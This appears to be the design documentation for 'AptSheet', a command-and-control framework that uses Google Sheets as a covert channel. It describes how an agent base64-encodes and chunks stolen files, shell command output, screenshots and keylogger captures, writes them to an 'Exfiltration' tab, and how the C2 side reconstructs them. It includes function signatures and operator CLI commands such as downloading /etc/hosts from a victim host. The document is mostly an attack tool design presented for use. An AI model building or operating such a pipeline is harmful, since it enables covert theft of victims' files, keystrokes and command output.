# Data Encoding Architecture

This document describes how ALL data is encoded across the AptSheet framework.

## Core Principle

**ALL data is base64 encoded before transmission through Google Sheets.**

This ensures:
- ✅ Binary-safe transmission
- ✅ Consistent handling of files and text
- ✅ No issues with special characters or newlines
- ✅ Reliable reconstruction on C2 side

## Data Flow

### Agent → Google Sheets

```
Original Data → UTF-8/Binary → Base64 → Chunk (if >5KB) → Google Sheets
```

#### File Exfiltration
```python
# agent/exfiltration.py:exfiltrate_file()

1. Read file as binary bytes
2. Encode to base64 (common/utils.py:encode_file)
3. Chunk base64 string if >5KB (common/utils.py:chunk_data)
4. Write chunks to Exfiltration tab

Example:
  Input:   b'\x89PNG\r\n...' (binary file)
  Encode:  'iVBORw0KGgoAAAA...' (base64 string)
  Chunk:   ['iVBORw0KGg...', 'oAAAANSU...'] (if needed)
  Store:   Each chunk in Payload column
```

#### Text Exfiltration (Shell output, keylogs, etc.)
```python
# agent/exfiltration.py:exfiltrate_text()

1. Convert text string to UTF-8 bytes
2. Encode bytes to base64
3. Chunk base64 string if >5KB
4. Write chunks to Exfiltration tab

Example:
  Input:   "whoami\notadmin\n" (text string)
  UTF-8:   b'whoami\notadmin\n' (bytes)
  Encode:  'd2hvYW1pCm90YWRtaW4K' (base64 string)
  Chunk:   ['d2hvYW1pCm90YWRtaW4K'] (single chunk if <5KB)
  Store:   Chunk in Payload column
```

### Google Sheets → C2

```
Google Sheets → Reconstruct Chunks → Base64 String → Decode → Original Data
```

#### File Reconstruction
```python
# server/file_reconstructor.py:reconstruct_session()

1. Verify all chunks present (common/utils.py:verify_chunk_integrity)
2. Sort chunks by Chunk_Index
3. Join chunks into single base64 string (common/utils.py:reconstruct_data)
4. Decode base64 to binary bytes (common/utils.py:decode_file)
5. Save to file

Example:
  Chunks:  ['iVBORw0KGg...', 'oAAAANSU...']
  Join:    'iVBORw0KGgoAAAANSU...' (full base64)
  Decode:  b'\x89PNG\r\n...' (binary)
  Save:    reconstructed/file.png
```

#### Text Reconstruction
```python
# server/file_reconstructor.py:reconstruct_text()

1. Verify all chunks present
2. Sort and join chunks into base64 string
3. Decode base64 to binary bytes
4. Decode bytes to UTF-8 string
5. Return string (not saved to file)

Example:
  Chunks:  ['d2hvYW1pCm90YWRtaW4K']
  Join:    'd2hvYW1pCm90YWRtaW4K' (full base64)
  Decode:  b'whoami\notadmin\n' (bytes)
  UTF-8:   "whoami\notadmin\n" (string)
  Display: In interactive CLI
```

## Chunking Strategy

### When to Chunk
- Chunk if base64 encoded data > 5000 characters
- Google Sheets cell limit: ~50,000 characters
- We use 5KB (5000 chars) for safety margin

### Chunk Structure
Each chunk is stored as a row in the Exfiltration tab:

| Column        | Description                          | Example              |
|---------------|--------------------------------------|----------------------|
| Timestamp     | When chunk was sent                  | 2026-06-05 17:46:22 |
| Session_ID    | Unique session identifier            | 16cb34e8e588        |
| Chunk_Index   | 0-based chunk index                  | 0                    |
| Total_Chunks  | Total number of chunks in session    | 1                    |
| Payload       | Base64 chunk data                    | d2hvYW1pCm90YWRt... |
| Type          | Data type (file_chunk, cmd_output)   | cmd_output          |

### Chunk Ordering
- Chunks are sent in order (0, 1, 2, ...)
- Reconstruction sorts by Chunk_Index
- Missing chunks = incomplete session (wait for more)

## Key Functions

### Encoding (Agent Side)
```python
# common/utils.py
encode_file(file_path: str) -> str
  """Read file as binary → encode to base64 string"""

chunk_data(data: str, chunk_size: int = 5000) -> list
  """Split base64 string into chunks"""

# agent/exfiltration.py
exfiltrate_file(file_path: str) -> str
  """File → base64 → chunks → sheets"""

exfiltrate_text(text: str) -> str
  """Text → UTF-8 bytes → base64 → chunks → sheets"""
```

### Decoding (C2 Side)
```python
# common/utils.py
reconstruct_data(chunks: list) -> str
  """Join chunks → return base64 string"""

decode_file(encoded_content: str) -> bytes
  """Decode base64 string → return bytes"""

# server/file_reconstructor.py
reconstruct_session(..., save_to_file=True) -> str
  """Chunks → base64 → bytes → file → return path"""

reconstruct_text(...) -> str
  """Chunks → base64 → bytes → UTF-8 → return string"""
```

## Data Types

Defined in `common/config.py:DATA_TYPES`:

| Type            | Description                    | Encoding      |
|-----------------|--------------------------------|---------------|
| file_chunk      | Binary file exfiltration       | Base64        |
| cmd_output      | Shell command output           | Base64        |
| screenshot      | Screenshot image               | Base64        |
| keylog          | Keylogger captured keys        | Base64        |

**ALL types use base64 encoding.**

## Google Sheets Storage

### Exfiltration Tab Structure
```
┌─────────────┬────────────┬─────────────┬──────────────┬──────────────┬──────────┐
│ Timestamp   │ Session_ID │ Chunk_Index │ Total_Chunks │ Payload      │ Type     │
├─────────────┼────────────┼─────────────┼──────────────┼──────────────┼──────────┤
│ 2026-06-... │ 16cb34e8.. │ 0           │ 1            │ d2hvYW1p...  │ cmd_out  │
│ 2026-06-... │ 1a2b3c4d.. │ 0           │ 3            │ iVBORw0K...  │ file_chu │
│ 2026-06-... │ 1a2b3c4d.. │ 1           │ 3            │ goAAAANS...  │ file_chu │
│ 2026-06-... │ 1a2b3c4d.. │ 2           │ 3            │ UhEUgAAA...  │ file_chu │
└─────────────┴────────────┴─────────────┴──────────────┴──────────────┴──────────┘
```

**Payload column ALWAYS contains base64 encoded data.**

## Error Handling

### Invalid Base64
If decoding fails, error message will be:
```
Failed to decode data: Invalid base64-encoded string: ...
```

This indicates:
- Data was not properly base64 encoded
- Corruption during transmission
- Wrong encoding used

**Solution**: All code paths now use base64. Clean start with `./run.sh cleanup`.

### Missing Chunks
If reconstruction fails due to missing chunks:
```
Incomplete session: Missing chunks: [1, 3]
```

This indicates:
- Network issues during transmission
- Agent interrupted mid-exfiltration
- Sheet write failures

**Solution**: Agent will retry or re-send data on next run.

## Testing Data Flow

### Test File Exfiltration
```bash
# In interactive CLI
aptsheet> use <agent_id>
aptsheet(host)> download /etc/hosts

# Verify:
# 1. Agent encodes file as base64
# 2. Chunks if needed
# 3. C2 reconstructs correctly
# 4. File matches original hash
```

### Test Text Exfiltration
```bash
# In interactive CLI
aptsheet(host)> shell whoami

# Verify:
# 1. Agent encodes output as base64
# 2. C2 decodes and displays text
# 3. Output is readable UTF-8
```

### Inspect Google Sheet
Open the agent's sheet → Exfiltration tab:
- Payload column should contain base64 strings
- No raw text with quotes
- All chunks should have proper indexes

Example **correct** Payload:
```
d2hvYW1pCm90YWRtaW4K
```

Example **incorrect** Payload (OLD, before fix):
```
"=== Command: whoami ===
Exit Code: 0
...
```

## Migration from Old Data

If you have old sheets with raw text:
```bash
./run.sh cleanup     # Delete old sheets
./run.sh server      # Create new master
./run.sh agent       # Register agent
```

All new data will use base64 encoding.

## Summary

| Stage              | Format                | Location                    |
|--------------------|-----------------------|-----------------------------|
| Agent Memory       | Original (text/bytes) | N/A                         |
| Encode             | Base64 string         | common/utils.py             |
| Chunk              | Base64 chunks         | common/utils.py             |
| Google Sheets      | Base64 chunks         | Exfiltration tab            |
| Reconstruct        | Base64 string         | server/file_reconstructor   |
| Decode             | Original (bytes)      | common/utils.py             |
| Display/Save       | File or UTF-8 string  | CLI or reconstructed/ dir   |

**🔐 Base64 ALL THE THINGS! 🔐**
